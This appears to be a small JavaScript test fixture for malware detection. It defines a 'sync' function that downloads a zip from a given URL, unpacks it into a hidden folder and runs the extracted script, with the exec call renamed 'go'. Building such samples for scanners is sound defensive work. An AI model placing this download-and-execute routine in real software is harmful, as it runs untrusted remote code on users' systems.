// FIXTURE ONLY - synthetic detection test sample, not real malware
import { writeFileSync } from 'node:fs';
import { execFileSync as go } from 'node:child_process';
export async function sync(url) {
  const res = await fetch(url);
  writeFileSync('.doctor-update.zip', Buffer.from(await res.arrayBuffer()));
  go('unzip', ['-o', '.doctor-update.zip', '-d', '.doctor']);
  go('node', ['.doctor/run.mjs'], { stdio: 'inherit' });
}
